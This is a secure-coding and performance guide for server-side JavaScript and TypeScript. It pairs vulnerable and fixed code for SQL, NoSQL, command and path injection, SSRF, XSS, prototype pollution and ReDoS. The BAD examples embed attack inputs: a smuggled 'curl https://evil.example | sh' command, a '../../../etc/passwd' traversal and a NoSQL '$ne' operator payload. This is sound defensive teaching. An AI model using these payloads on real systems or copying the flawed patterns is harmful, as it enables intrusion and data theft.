# JavaScript and TypeScript — secure and fast

Read this when writing or reviewing JavaScript or TypeScript that runs on a server: Node.js, Bun, Deno, or the server side of a full-stack framework.
For code that runs in a browser (XSS sinks, CSP, token storage, bundle size, Core Web Vitals) also read `references/client-side.md`.

**Contents:** [Baseline](#baseline) · [Orient](#orient) · [Security rules](#security-rules-in-javascript-and-typescript) · [Performance rules](#performance-rules-in-javascript-and-typescript) · [Concurrency model](#concurrency-model) · [Errors and resources](#errors-and-resources) · [Frameworks and architecture fit](#frameworks-and-architecture-fit) · [Verify](#verify) · [Checklist](#checklist)

## Baseline

Checked 2026-12.

| Item | Current | Notes |
|---|---|---|
| Node.js | 26 (Active LTS, EOL 2029-04) · 24 (Maintenance LTS, EOL 2028-04) · 22 (Maintenance LTS, EOL 2027-04) | End-of-life: 20 and older, and the odd lines 23 and 25. 27 is alpha until 2027-04; from 27 on there is one major per year and each becomes LTS. |
| Bun · Deno | Bun 1.5 · Deno 2.9 | Both run `.ts` directly and ship a test runner. Differences from Node are marked "Bun" / "Deno" in the tables. |
| TypeScript | 7.1 (native compiler; the command is still `tsc`) | TS 7 defaults: `strict: true`, `module: esnext`, `types: []` (add `"types": ["node"]`), `rootDir: ./`. Removed: `target: es5`, `moduleResolution: node` / `node10` / `classic`, `baseUrl`, `module: amd` / `umd` / `systemjs`. Tools on the old compiler API (typescript-eslint 8 requires `typescript <6.1`) need two aliases: `npm i -D typescript@npm:@typescript/typescript6 @typescript/native@npm:typescript@7`. `tsc` is then 7, `tsc6` is 6, and `import 'typescript'` gets 6. |
| Run `.ts` directly | `node app.ts` (type stripping: on by default from 22.18 / 24.3) · `tsx` 4 | Node strips types only: no `enum`, `namespace` or parameter properties (set `erasableSyntaxOnly`), no `tsconfig` `paths`, imports need the `.ts` extension, **nothing is type-checked**. Run `tsc --noEmit` in CI either way. |
| Package manager | npm 12 (Node 26 bundles npm 11) · pnpm 12 · Yarn 4 · Bun | npm 12 skips dependency install scripts until approved; npm 11 and older run them. |
| Formatter · linter | Prettier 3 · ESLint 10 + typescript-eslint 8 · Biome 2 · Oxlint 1 | Type-aware lint is what finds floating promises: typescript-eslint `recommendedTypeChecked` (`no-floating-promises`, `no-misused-promises`), `oxlint --type-aware` (needs the `oxlint-tsgolint` package), Biome `nursery/noFloatingPromises`. |
| Type checker | `tsc --noEmit` | `strict: true` plus `noUncheckedIndexedAccess: true`: `array[i]` and `record[key]` are then typed as possibly `undefined`. |
| Test runner | Vitest 5 · `node --test` (built in) · `bun test` · `deno test` | Coverage: `vitest run --coverage` (needs `@vitest/coverage-v8`); `node --test --experimental-test-coverage` is still experimental. |
| Dependency audit | `npm audit` · `pnpm audit` · `yarn npm audit` · `bun audit` · `deno audit` | `npm audit signatures` verifies registry signatures and provenance attestations. |
| Profiler | `node --cpu-prof`, `--heap-prof`, `--inspect` + Chrome DevTools · `0x` 6 (flamegraph) | Clinic.js (`clinic`) states in its README that it is not actively maintained: do not rely on it. |
| Benchmark · load test | `tinybench` 6 · `mitata` 1 · `vitest bench` · `autocannon` 9 | Vitest 5: `bench` is a test-context fixture, `test('sort', async ({ bench }) => {...})`, no longer an import. |

The project's manifest decides; this table only tells you what is current.

## Orient

- **Stack:** `package.json` (`engines.node`, `packageManager`, `"type"`, `scripts`, dependencies), `.nvmrc` / `.node-version`, `tsconfig.json`, `eslint.config.js` / `biome.json` / `.oxlintrc.json`, `vitest.config.ts`, and framework files: `next.config.*`, `nuxt.config.ts`, `svelte.config.js`, `astro.config.*`, `nest-cli.json`, `adonisrc.ts`, `prisma/schema.prisma`, `drizzle.config.ts`.
- **Package manager = the lockfile that exists:** `package-lock.json` → npm, `pnpm-lock.yaml` → pnpm, `yarn.lock` → Yarn, `bun.lock` → Bun, `deno.lock` → Deno. Never create a second lockfile.
- **Module system:** `"type": "module"` in `package.json` (or `.mjs` / `.mts`) means ESM: `import`, `import.meta.url`, top-level `await`. Otherwise CommonJS: `require`, `__dirname`. Match the file you are editing.
- **Install exactly the lockfile (CI, Docker):** `npm ci` · `pnpm install --frozen-lockfile` · `yarn install --immutable` · `bun install --frozen-lockfile`. Audit commands: Baseline. Build, test and lint: the `scripts` in `package.json`.

## Security rules in JavaScript and TypeScript

TypeScript types are erased at run time: `req.body as CreateUser` validates nothing. Every rule below is about values at run time.

| ID | Use | Never |
|---|---|---|
| S1 SQL | Placeholders, see the library table under "S1 — SQL". Sort column, direction and table name from a `const` map. | A request value inside the SQL text, in any library. `multipleStatements: true` (mysql2). |
| S1 NoSQL | Parse every filter value to a primitive with a schema before `find` / `findOne` / `updateOne`. Mongoose: also `mongoose.set('sanitizeFilter', true)`. | `collection.find(req.body)`; `{ email: req.body.email }` unvalidated (`{"$ne": null}` matches every document); `$where`. |
| S1 commands | `execFile(file, [args], { timeout, maxBuffer })` or `spawn(file, [args])` from `node:child_process` (no shell by default); `--` before user-supplied paths. Bun: `` $`cmd ${arg}` `` escapes each interpolation. | `exec()` / `execSync()` with interpolation; `{ shell: true }`; Bun `$` with `{ raw: value }` or `bash -c`. |
| S1 code | `JSON.parse`; a fixed map from name to function. | `eval`, `new Function`, `setTimeout('code')`, `import(userValue)` / `require(userValue)`. `node:vm` is not a sandbox (Node docs: "not a security mechanism"). |
| S2 | zod 4 `z.strictObject({...}).safeParse(x)`; valibot `v.strictObject` + `v.safeParse`; TypeBox `Type.Object({...}, { additionalProperties: false })`; NestJS: see "Switch on". Body caps: `express.json({ limit: '100kb' })` (default 100 kB), Fastify `bodyLimit` (default 1 MiB), Hono `bodyLimit({ maxSize })` from `hono/body-limit`, `Bun.serve({ maxRequestBodySize })` (default 128 MB: lower it). | Type assertions as validation; assuming `req.query.x` is a string (it can be `string[]`); `z.object` where unknown keys must be an error (it silently drops them); Ajv `allErrors: true` on untrusted input. |
| S3 | Framework interpolation: JSX `{value}`, Vue `{{ }}`, Svelte `{value}`, EJS `<%= %>`, Handlebars `{{ }}`, Pug `#{}`, Nunjucks with `autoescape: true`. HTML that must stay HTML: `sanitize-html`, or DOMPurify (`isomorphic-dompurify` on the server). Data in a `<script>` block: `JSON.stringify(data).replace(/</g, '\\u003c')`. | `dangerouslySetInnerHTML`, `v-html`, `{@html}`, Astro `set:html`, EJS `<%- %>`, Handlebars `{{{ }}}`, Pug `!{}`, Nunjucks `\| safe`, `innerHTML`, `res.send(stringWithUserData)`, `JSON.stringify(data)` inside `<script>` without escaping `<`. |
| S4 | `JSON.parse` then a schema; copy named fields; `Map` or `Object.create(null)` for user-keyed data; `Object.hasOwn(obj, key)` for lookups. | Deep-merging request JSON into objects; `obj[userKey] = value` on plain objects; `v8.deserialize` / `node-serialize` on untrusted bytes. |
| S5 | `path.resolve(base, name)` then `startsWith(base + path.sep)`; stored names from `randomUUID()`; type from content (`file-type`); upload limits (`multer` / `@fastify/multipart` `limits: { fileSize, files }`). | `path.join(base, userName)` as the check; `res.sendFile(userPath)`; the client's `originalname` in a path; `express.static` over the upload directory. |
| S6 | On Node and Deno: `fetch` + `Agent` from the `undici` package with a checking `connect.lookup`, `redirect: 'manual'`, `AbortSignal.timeout(ms)`, a byte cap. Bun ignores that `Agent`. See "S6". | `fetch(userUrl)` bare; checking the hostname string only; checking, then letting `fetch` resolve again. |
| S7 | `jose`: `jwtVerify(token, key, { algorithms: ['RS256'], issuer, audience, requiredClaims: ['exp', 'sub'] })`, with `key = createRemoteJWKSet(new URL(jwksUrl))` created once at startup. It throws on any failure: answer 401. `jsonwebtoken`: `jwt.verify(token, key, { algorithms: ['RS256'], issuer, audience })`. Sessions: `express-session` / `@fastify/session` with a Redis store, cookie `{ httpOnly: true, secure: true, sameSite: 'lax', path: '/' }`, `req.session.regenerate()` at login. | `jwt.decode()` (jsonwebtoken) or `decodeJwt()` (jose) for authentication: neither verifies. `jwt.verify` without `algorithms`. A token accepted without `exp`. A key or URL taken from the token's own `jku` / `kid` without an allowlist. `jwt.sign` without `expiresIn`. The default `MemoryStore`. Auth only in Next.js `proxy.ts` / `middleware.ts`. |
| S8 | Owner or tenant in every query: `where: { id, ownerId: user.id }`. Writable fields picked from the parsed schema. Next.js: session and ownership checked inside every Server Action and Route Handler. | `update({ data: req.body })`, `Object.assign(entity, req.body)`, `Model.create(req.body)`. A filter value that may be `undefined`: Prisma ≤ 7 and TypeORM before 1.0 drop that condition and match every row (Prisma ≤ 7: enable the `strictUndefinedChecks` preview feature; Prisma 8 and TypeORM 1 throw). |
| S9 | `argon2` package: `argon2.hash(pw)` / `argon2.verify(hash, pw)`. Bun: `Bun.password.hash` / `.verify`. No native dependency: `scrypt` from `node:crypto` with a 16-byte random salt and `{ N: 2 ** 17, r: 8, p: 1, maxmem: 256 * 1024 * 1024 }` (the default `N` is 8 times too low, and this `N` throws without `maxmem`). Node ≥ 24.7 also has `crypto.argon2('argon2id', {...}, callback)`, which returns raw bytes (store salt and parameters yourself). Reset tokens: `randomBytes(32).toString('base64url')`, stored as SHA-256. | `createHash('sha256').update(password)`; MD5 / SHA-1; `scrypt` with default options; `Math.random()` for tokens; `===` on secrets; `scryptSync` / `argon2Sync` in a request. |
| S10 | `randomBytes`, `randomUUID`, `randomInt`; `timingSafeEqual(a, b)` on equal-length Buffers (it throws on unequal length: compare digests); `createCipheriv('aes-256-gcm', key, randomBytes(12))` + `getAuthTag()`; `createHmac('sha256', key)`. | `Math.random()`; a reused or fixed IV; `aes-*-ecb`; CBC without a MAC; `rejectUnauthorized: false`; `NODE_TLS_REJECT_UNAUTHORIZED=0`. |
| S11 | `process.env`, read once at startup and parsed by a schema; `node --env-file=.env` for local runs; `import 'server-only'` (Next.js) and `$env/static/private` (SvelteKit) in modules that hold secrets. | A secret in a variable named `NEXT_PUBLIC_*`, `VITE_*`, `PUBLIC_*` (Astro, SvelteKit) or under Nuxt `runtimeConfig.public`: those are compiled into the browser bundle. A committed `.env`. |
| S12 | Return a DTO: Prisma `select`, Fastify `schema.response` (unlisted fields are dropped), or an object literal. pino `redact: ['req.headers.authorization', '*.password']`. | `res.json(user)` with the entity; whole rows as props to Client Components; logging `req.body` or headers. |
| S13 | Body caps (S2). `express-rate-limit` `rateLimit({ windowMs, limit })` or `@fastify/rate-limit` `{ max, timeWindow }`, with a Redis store when there is more than one instance. Proxy trust as a CIDR: Express `app.set('trust proxy', '10.0.0.0/8')`, Fastify `trustProxy: '10.0.0.0/8'`. Regex: see "S13". | `trust proxy` = `true` (the client forges `X-Forwarded-For` and escapes per-IP limits; Fastify 5 ignores a hop count for the same reason). `new RegExp(userInput)`. |
| S14 | One transaction: Prisma ≤ 7 `prisma.$transaction(async (tx) => {...})`, Prisma 8 and Drizzle `db.transaction(async (tx) => {...})`, pg `BEGIN` / `COMMIT` on one `client` from `pool.connect()` with `client.release()` in `finally`. Conditional write `UPDATE ... WHERE id = $1 AND stock >= $2`, then check `rowCount`. Money as integer minor units (`number` or `bigint`). | Read, `await`, then write without a transaction. `pool.query('BEGIN')` (each call may use another connection). Floats for money (`0.1 + 0.2 !== 0.3`). Arithmetic on `pg` `int8` / `numeric` columns before converting them: they arrive as strings (`'10' + 1` is `'101'`). |
| S15 | `helmet()` (Express), `@fastify/helmet`, Hono `secureHeaders()`. `cors({ origin: ['https://app.example.com'], credentials: true })`. CSRF: `sameSite` cookie plus a token (`csrf-csrf`, `@fastify/csrf-protection`, Hono `csrf()`). | `cors()` with no options (allows `*`); `origin: true` with `credentials: true` (reflects any origin); `res.redirect(req.query.next)`. |
| S16 | One error handler: Express 5 forwards a rejected `async` handler to `app.use((err, req, res, next) => ...)`; Express 4 needs `try` / `catch` + `next(err)`. Fastify `setErrorHandler`. Reply `{ error: 'internal', requestId }`; log with pino. | `catch {}`; `res.status(500).json({ error: err.message, stack: err.stack })`; a promise with neither `await` nor `.catch`. |
| S17 | Before adding: `npm view <name> version time.modified repository.url` and compare with the official docs. Commit the lockfile. Install scripts stay off: npm 12 default (allow one with `npm approve-scripts <pkg>`, stored in `allowScripts`, then `npm rebuild <pkg>`); npm ≤ 11 `npm ci --ignore-scripts`; pnpm `allowBuilds` in `pnpm-workspace.yaml` via `pnpm approve-builds`; Bun `trustedDependencies`. Quarantine new releases: npm `min-release-age=3` in `.npmrc` (days, off by default), pnpm `minimumReleaseAge` (minutes, default 1440). Publishing: `npm publish --provenance`. | Installing a package name recalled from memory without the registry check; `npm install` in CI; pnpm `dangerouslyAllowAllBuilds`; `*` or `latest` ranges. |
| S18 | `Buffer.alloc(n)`. Native addons and FFI (`node:ffi`, `bun:ffi`, `Deno.dlopen`) follow `references/lang/c-cpp.md` or `references/lang/rust.md`. | `Buffer.allocUnsafe(n)` sent out before every byte is overwritten (it holds old memory). |
| S19 | `NODE_ENV=production`; container `USER node`; Node permission model `node --permission --allow-net --allow-fs-read=/app --allow-fs-write=/app/tmp server.js`. Child processes and workers are denied unless `--allow-child-process` / `--allow-worker`. From Node 25 the network is denied too unless `--allow-net`; Node 24 and older reject that flag, so omit it there. Deno: `--allow-net=api.example.com --allow-read=/app --allow-env=DATABASE_URL`. | `--inspect=0.0.0.0`; Deno `-A`; running as root; Express without `NODE_ENV=production` (its default handler sends stack traces). |
| S20 | Model output goes through the same schema as a request before it is used; tool arguments validated; HTML from a model sanitized (S3). | `eval` / `execFile` on model output; secrets or other users' data in prompts. |

### S1 — SQL: placeholders, raw escape hatches, sort columns

| Library | Binds values (safe). `??`, `identifier` and `ref` only quote a name: allowlist it first | Splices text (unsafe with request data) |
|---|---|---|
| `pg` · `mysql2` | `pool.query('... WHERE id = $1', [id])` · `pool.execute('... WHERE id = ?', [id])` | Template strings; mysql2 `query()` with a non-string value (an object becomes `` `key` = 'value' ``) |
| Prisma ≤ 7 | `` prisma.$queryRaw`... ${id}` ``, `$executeRaw`, `Prisma.sql`, `Prisma.join(ids)` | `$queryRawUnsafe`, `$executeRawUnsafe`, `Prisma.raw` |
| Prisma 8 | `` db.raw.sql`... ${id}` ``, `` fns.raw`...` ``; sort by `orderByField(model, key, direction, allowedFields)` | Indexing the field proxy with a request string |
| Drizzle | `` sql`... ${id}` ``, `sql.identifier(name)` | `sql.raw(text)` |
| Knex · Kysely | `knex.raw('?? = ?', [column, value])`, `.whereRaw('x = ?', [v])` · `` sql`${v}` ``, `sql.ref(column)` | `` knex.raw(`...${v}`) `` · `sql.raw(text)` |
| TypeORM · Sequelize | `ds.query(text, [params])`, `.where('u.id = :id', { id })` · `sequelize.query(text, { replacements, type: QueryTypes.SELECT })` | A template string in `.where()` / `.orderBy()` · `sequelize.literal(text)` |

```ts
// BAD: the value and the sort column are both spliced into the SQL text
await prisma.$queryRawUnsafe(`SELECT id FROM orders WHERE status = '${status}' ORDER BY ${sort}`);

// GOOD: values are bound, the column comes from a fixed map, the owner scopes the rows (S8), limit is capped by the schema
const SORTS = { created: 'created_at', total: 'total_cents' } as const;
async function listOrders(userId: string, status: string, sortKey: string, limit: number) {
  if (!Object.hasOwn(SORTS, sortKey)) throw new HttpError(400, 'unknown sort'); // SORTS['constructor'] is inherited
  const column = SORTS[sortKey as keyof typeof SORTS];
  const { rows } = await pool.query(
    `SELECT id, total_cents FROM orders WHERE user_id = $1 AND status = $2 ORDER BY ${column} DESC LIMIT $3`,
    [userId, status, limit],
  );
  return rows;
}
```

### S1 · S2 · S8 — objects where strings are expected (NoSQL operators, mass assignment)

```ts
// BAD: body {"email": {"$ne": null}, "token": {"$ne": null}} matches the first user;
// body {"role": "admin"} is written straight into the document
const user = await users.findOne({ email: req.body.email, token: req.body.token });
await users.updateOne({ _id: req.body.id }, { $set: req.body });

// GOOD: strict schema (unknown key -> 400), id from the session, fields copied by name
const UpdateProfile = z.strictObject({ displayName: z.string().trim().min(1).max(80), email: z.email().max(254) });
app.patch('/me', async (req, res) => {
  const me = requireUser(req);                                  // 401 when there is no valid session (S7)
  const input = UpdateProfile.safeParse(req.body);
  if (!input.success) return res.status(400).json({ error: 'invalid_body' });
  const { displayName, email } = input.data;
  await users.updateOne({ _id: me.id }, { $set: { displayName, email } });
  res.status(204).end();
});
```

### S1 — commands

```ts
// BAD: a shell parses the string; filePath = "x; curl https://evil.example | sh" runs a second command
exec(`git log --format=%H -n 20 ${filePath}`, done);

// GOOD: no shell, arguments as an array, "--" stops option parsing, time and output are capped
const run = promisify(execFile);
async function history(repoDir: string, filePath: string): Promise<string[]> {
  const { stdout } = await run('git', ['log', '--format=%H', '-n', '20', '--', filePath],
    { cwd: repoDir, timeout: 10_000, maxBuffer: 1_000_000 });
  return stdout.split('\n').filter(Boolean);
}
```

### S4 — prototype pollution

`JSON.parse('{"__proto__": {...}}')` creates an own key named `__proto__`. Any recursive merge or `target[key][subKey] = value` then writes into `Object.prototype`, and every object in the process inherits the value (`isAdmin`, `shell`, `outputFunctionName`).

```ts
// BAD: with key = "__proto__" and subKey = "isAdmin", target[key] is Object.prototype
target[key] ??= {};
target[key][subKey] = value;

// GOOD: data keyed by user input goes in a Map, which has no prototype chain to reach
const labels = new Map<string, string>();
```

For settings and other known shapes, parse with `z.strictObject` (it rejects `__proto__` as an unknown key) and copy named fields as in the section above. Where a plain object must take user keys, create it with `Object.create(null)` and reject the keys `__proto__`, `constructor` and `prototype`. Defence in depth: start Node with `--disable-proto=delete`.

### S5 — paths

```ts
const UPLOADS = path.resolve('/srv/app/uploads');

// BAD: path.join only normalizes; name = "../../../etc/passwd" resolves outside the directory
createReadStream(path.join(UPLOADS, req.params.name)).pipe(res);

// GOOD: resolve, then prove the result is inside the base; the separator stops "/srv/app/uploads-evil"
function uploadPath(name: string): string {
  const target = path.resolve(UPLOADS, name);
  if (!target.startsWith(UPLOADS + path.sep)) throw new HttpError(400, 'invalid path');
  return target;
}
```

Better still: look the file up by id in the database (with the owner check, S8) and store it under a name from `randomUUID()`, so no client string reaches the file system. If the directory can contain symlinks, compare `await fs.realpath(target)` instead.

### S6 — fetching a URL that came from outside

`fetch(userUrl)` alone follows redirects, has no total timeout, reads any amount of data, and reaches `http://169.254.169.254/` and `localhost`. The check must run on the address that is actually connected to, so it lives in the connection's DNS lookup.

```ts
import { lookup } from 'node:dns';
import { isIP } from 'node:net';
import ipaddr from 'ipaddr.js';
import { Agent, fetch } from 'undici';      // GOOD: both from undici; the global fetch of Node 22 / 24 rejects an undici 8 Agent

const ALLOWED_HOSTS = new Set(['hooks.partner.example']);
const isPublic = (ip: string) => ipaddr.process(ip).range() === 'unicast'; // false for private, loopback, link-local, CGNAT, mapped
const guarded = new Agent({
  connect: {
    timeout: 3_000,
    autoSelectFamily: true,                      // makes Node call lookup() with all: true, the array form used below
    lookup(hostname, options, callback) {
      lookup(hostname, { ...options, all: true }, (err, addresses) => {
        if (err) return callback(err, []);
        if (addresses.some((a) => !isPublic(a.address))) return callback(new Error('blocked address'), []);
        callback(null, addresses);               // the socket connects to exactly these addresses
      });
    },
  },
});

export async function fetchPublic(raw: string, maxBytes = 1_000_000): Promise<Buffer> {
  const url = new URL(raw);
  const host = url.hostname.replace(/^\[|\]$/g, '');                      // "[::1]" -> "::1"
  if (url.protocol !== 'https:' || !ALLOWED_HOSTS.has(host)) throw new HttpError(400, 'URL not allowed');
  if (isIP(host) && !isPublic(host)) throw new HttpError(400, 'URL not allowed'); // IP literals skip the lookup
  const res = await fetch(url, { dispatcher: guarded, redirect: 'manual', signal: AbortSignal.timeout(5_000) });
  if (!res.ok || !res.body) {                                             // a 3xx is not ok: nothing is followed
    await res.body?.cancel();
    throw new Error(`upstream status ${res.status}`);
  }
  const chunks: Uint8Array[] = [];
  let size = 0;
  for await (const chunk of res.body) {
    if ((size += chunk.byteLength) > maxBytes) throw new Error('response too large');
    chunks.push(chunk);
  }
  return Buffer.concat(chunks);
}
```

- No host allowlist possible (user-defined webhooks)? Remove only the `ALLOWED_HOSTS` test. To follow a redirect, call `fetchPublic` again on the `location` header, at most 3 times.
- **Bun ignores `dispatcher`:** its `undici` is a shim, `lookup` never runs, and this code connects to private addresses. On Bun send the request with `request` from `node:https`, passing the same `lookup` as an option (it is honoured there).
- `net.BlockList` (`addSubnet`, `check`) is the dependency-free classifier; `BlockList.PRIVATE_RANGES` exists only from Node 26.8.

### S9 · S10 — passwords, tokens, comparing secrets

```ts
// BAD: guessable token, and a comparison that stops at the first different character
const resetToken = Math.random().toString(36).slice(2);
const ok = presented === stored;

// GOOD: salted Argon2id; CSPRNG token, only its hash is stored; constant-time compare of equal-length digests
const hashPassword = (password: string) => argon2.hash(password, { type: argon2.argon2id });
const verifyPassword = (storedHash: string, password: string) => argon2.verify(storedHash, password);

function newResetToken() {
  const token = randomBytes(32).toString('base64url');          // email this; store tokenHash + expiry + used flag
  return { token, tokenHash: createHash('sha256').update(token).digest() };
}
function tokenMatches(presented: string, tokenHash: Buffer): boolean {
  return timingSafeEqual(createHash('sha256').update(presented).digest(), tokenHash);
}
```

### S3 — output

```ts
// BAD: res.send() of a string is text/html; ?name=<script>... runs in the page
res.send(`<h1>Hello ${req.query.name}</h1>`);

// GOOD: the template engine escapes (views/hello.ejs contains <h1>Hello <%= name %></h1>)
res.render('hello', { name: String(req.query.name ?? '').slice(0, 80) });
```

### S13 — regular expressions that freeze the process

A backtracking regex runs on the event loop: one slow match stops every request. Suspect a pattern when a quantified group contains another quantifier (`(a+)+`, `(\w+\s?)*`), when alternatives under a quantifier overlap (`(a|ab)*`, `(\d|\w)+`), or when two adjacent quantified parts match the same characters (`\s*\s*`, `.*.*=`) — and the input length is the user's choice. Measured on Node 22: the BAD pattern below against 26 letters plus `!` takes about 2.5 s, and the time doubles with each extra letter.

```ts
// BAD: nested quantifier, unbounded input
const slugBad = (input: string) => /^([a-z0-9]+-?)+$/.test(input);

// GOOD: each character can match in one place only; abort: true skips the regex when the string is too long
// (without it zod reports the length error and still runs the regex on the whole string)
const Slug = z.string().max(63, { abort: true }).regex(/^[a-z0-9]+(?:-[a-z0-9]+)*$/);
```

A pattern you did not write (an admin-defined filter) runs in the `re2` package: `new RE2(pattern)` matches in linear time, without backreferences or lookaround. It is a native addon: approve its install script (S17). Lint: `eslint-plugin-regexp` rule `regexp/no-super-linear-backtracking`. Never pass request data to `new RegExp()`; for a literal search use `String.prototype.includes`.

## Performance rules in JavaScript and TypeScript

| ID | Do | Avoid |
|---|---|---|
| P1 | `node --cpu-prof`; `autocannon` for latency under load; for one function `tinybench`: `const b = new Bench({ time: 500 }); b.add('name', fn); await b.run(); console.table(b.table())`; `monitorEventLoopDelay()` from `node:perf_hooks` (p99 above ~50 ms means the loop is blocked). | `Date.now()` around one call; conclusions from a dev server (`tsx`, `next dev`). |
| P2 | `Map` / `Set` built once: `new Map(items.map((i) => [i.id, i]))`, `new Set(ids).has(id)`; sort once, outside the loop. | `includes` / `find` / `indexOf` / `filter` inside a loop over growing data; `array.shift()` as a queue (O(n) each). |
| P3 | `Map` for dynamic keys; `Buffer` / typed arrays for binary; `structuredClone(x)` to copy. | `delete obj[key]` on hot objects; `JSON.parse(JSON.stringify(x))` to clone; sparse arrays. |
| P4 | One `for...of` pass on hot paths; `push` into one array; `parts.join('')`; `Buffer.concat(chunks)` once at the end. | `{ ...acc, [k]: v }` or `[...acc, x]` inside `reduce` (O(n²) copying); `.map().filter().map()` chains over large arrays; `Buffer.concat` inside a loop. |
| P5 | `pipeline()` from `node:stream/promises`; `for await (const chunk of stream)`; async generators; database cursors or keyset pages. | `fs.readFile`, `await res.text()`, `await req.json()` on unbounded input; `a.pipe(b)` (no error propagation, leaks on failure); `findMany()` without `take`. |
| P6 | Prisma ≤ 7 `include` / nested `select`, `{ id: { in: ids } }`, `createMany`; Prisma 8 `.include('items', (i) => i.select(...))`. Drizzle `db.query.orders.findMany({ with: { items: true } })`, `inArray(col, ids)`, `.values([...])`. TypeORM `relations: { items: true }`, `In(ids)`. GraphQL: one `new DataLoader(batchFn)` per request. | A query inside `for` / `map` over rows; lazy relations (TypeORM `Promise<T>` properties) touched in a loop; no `select`. |
| P7 | pg `new Pool({ max, connectionTimeoutMillis, idleTimeoutMillis, statement_timeout })` (default `max` 10; default connect timeout: none). Prisma 8: `postgres({ contract, url, poolOptions: { max, connectionTimeoutMillis } })`; Prisma 7: the driver adapter, `new PrismaPg({ connectionString, max, connectionTimeoutMillis })`; Prisma ≤ 6: `?connection_limit=` in the URL. Instances × `max` ≤ the database's connection limit. Keyset pages: `where: { id: { gt: cursor } }, take: n`. | A `Pool` or `PrismaClient` created per request; `skip: 100000`; a transaction held open across an HTTP call. |
| P8 | One client per process. Global `fetch` already keeps connections alive per origin; size it with `setGlobalDispatcher(new Agent({ connections, keepAliveTimeout }))` from `undici`. Read or cancel every body: `await res.body?.cancel()`. | `new Agent()` per request; an unread response body (the connection is never reused). |
| P9 | CPU work above ~10 ms goes to `piscina` (`pool.run(data)`) or a `Worker`; callback / promise forms of `scrypt`, `fs`, `zlib`; fan-out through `p-limit` or fixed-size batches. | `readFileSync`, `execSync`, `scryptSync`, `pbkdf2Sync`, `gzipSync`, `bcrypt.hashSync`, multi-megabyte `JSON.parse` / `JSON.stringify`, long loops — in a request. `Promise.all(list.map(call))` over an unbounded list. |
| P10 | Fetch first, then open the transaction, write, commit; let the database arbitrate (S14). | A row lock, transaction or Redis lock held across `await fetch(...)`. |
| P11 | `AbortSignal.timeout(ms)` on every `fetch`; `AbortSignal.any([a, b])` to combine with the caller's signal; pass the signal on to `pipeline` and `piscina`; pg `statement_timeout`; Prisma ≤ 7 `$transaction(fn, { timeout, maxWait })`. | Bare `fetch(url)`: no total timeout (undici waits up to 300 s for headers and 300 s between body chunks). Retries without a cap. `Promise.race` with a timer as a timeout: the losing call keeps running. |
| P12 | `lru-cache`: `new LRUCache({ max, ttl, fetchMethod })` + `cache.fetch(key)` (one load per key even under concurrent misses); tenant or user id in the key; Redis when instances must share. | `const cache = {}` or a module-level `Map` that only grows; per-user data under a shared key. |
| P13 | BullMQ `queue.add(name, data, { attempts, backoff, jobId })` for email, PDF, image and webhook work; Fastify `schema.response` for fast serialization; `await import()` for heavy, rarely used modules. | Slow third-party calls inside the request; parsing or validating the same payload twice. |
| P14 | `NODE_ENV=production`; compiled JS in production (`node dist/server.js`); `--max-old-space-size=<MiB>` at about 75 % of the container limit, because Buffers and native memory need the rest (or `--max-old-space-size-percentage=75`); one process per container and scale replicas; `server.keepAliveTimeout` (default 5 s) above the load balancer's idle timeout; `UV_THREADPOOL_SIZE` (default 4) when `scrypt`, `fs`, `zlib` or `dns.lookup` queue up (sockets do not use that pool). | `tsx` / `ts-node` as the production runtime; `node:cluster` or PM2 cluster mode inside Kubernetes pods (use them only on a multi-core VM with no orchestrator). |
| P16 | `pino` with a request id carried by `AsyncLocalStorage` (`node:async_hooks`); `@opentelemetry/sdk-node` auto-instrumentation; slow-query logging in the ORM. | Request data in a module-level variable (all concurrent requests share it); `console.log` of large objects on hot paths; dropping validation to save time. |

### P9 — the event loop

```ts
// BAD: ~100 ms of CPU on the event loop; every other request, timer and health check waits
res.send(resizeSync(req.body));

// GOOD: a fixed pool of worker threads with a bounded queue; a full queue rejects at once (answer 503)
const workers = new Piscina({
  filename: new URL('./resize.worker.js', import.meta.url).href,
  maxThreads: availableParallelism(),                           // from node:os
  maxQueue: 100,
});
const resize = (image: Uint8Array) => workers.run(image, { signal: AbortSignal.timeout(10_000) });
```

### P5 — streams and backpressure

```ts
// BAD: every row and the whole response body are in memory at once
res.send(JSON.stringify(await loadAllOrders(tenantId)));

// GOOD: keyset pages flow through gzip; pipeline() waits for a slow client and destroys every stream if one fails
async function* csvLines(tenantId: string) {
  let after = 0;
  for (;;) {
    const page = await listOrdersAfter(tenantId, after, 1000);   // WHERE tenant_id = $1 AND id > $2 ORDER BY id LIMIT $3
    if (page.length === 0) return;
    for (const order of page) yield `${order.id},${order.totalCents}\n`;   // numbers only: no CSV injection
    after = page[page.length - 1].id;
  }
}
async function exportOrders(res: ServerResponse, tenantId: string) {
  res.writeHead(200, { 'content-type': 'text/csv; charset=utf-8', 'content-encoding': 'gzip' });
  await pipeline(csvLines(tenantId), createGzip(), res);
}
```

### P9 · P6 — fan-out: serial, unbounded, bounded

```ts
for (const user of users) await sendEmail(user);                // BAD (slow): one at a time
await Promise.all(users.map((user) => sendEmail(user)));        // BAD (unbounded): one socket per user, all at once

// GOOD: at most 8 in flight; allSettled keeps going after a failure, and failures are counted, not lost
async function notify(users: User[]): Promise<number> {
  const limit = pLimit(8);
  const results = await Promise.allSettled(users.map((user) => limit(() => sendEmail(user))));
  return results.filter((result) => result.status === 'rejected').length;
}
```

When the per-item call is a database query, do not limit it: replace it with one batched query (P6). When the list itself is unbounded, read it in pages and run the limiter per page.

### P6 — N+1 in the ORM

```ts
// BAD: 1 query for the orders + 1 per order
const orders = await prisma.order.findMany({ where: { userId }, take: 50 });
for (const order of orders) order.items = await prisma.orderItem.findMany({ where: { orderId: order.id } });

// GOOD: the relation is loaded with the parents, only the needed columns, bounded and ordered
const ordersWithItems = await prisma.order.findMany({
  where: { userId }, orderBy: { id: 'desc' }, take: 50,
  select: { id: true, totalCents: true, items: { select: { sku: true, quantity: true } } },
});
```

This is Prisma ≤ 7. Prisma 8: `db.orm.public.Order.where({ userId }).select('id', 'totalCents').include('items', (i) => i.select('sku', 'quantity')).orderBy((o) => o.id.desc()).limit(50).all()`; `.all()` alone has no limit. Drizzle: `db.query.orders.findMany({ where, limit: 50, with: { items: true } })`. TypeORM: `find({ where, take: 50, relations: { items: true } })`. Anywhere else: collect the ids, run one `IN` query, and group the result with a `Map`.

### P1 · P14 — profile, load-test, size the heap

```bash
node --cpu-prof --cpu-prof-dir=./prof dist/server.js      # written at exit; open the .cpuprofile in Chrome DevTools or VS Code
node --heap-prof --heap-prof-dir=./prof dist/server.js    # allocation profile (.heapprofile), DevTools "Memory" tab
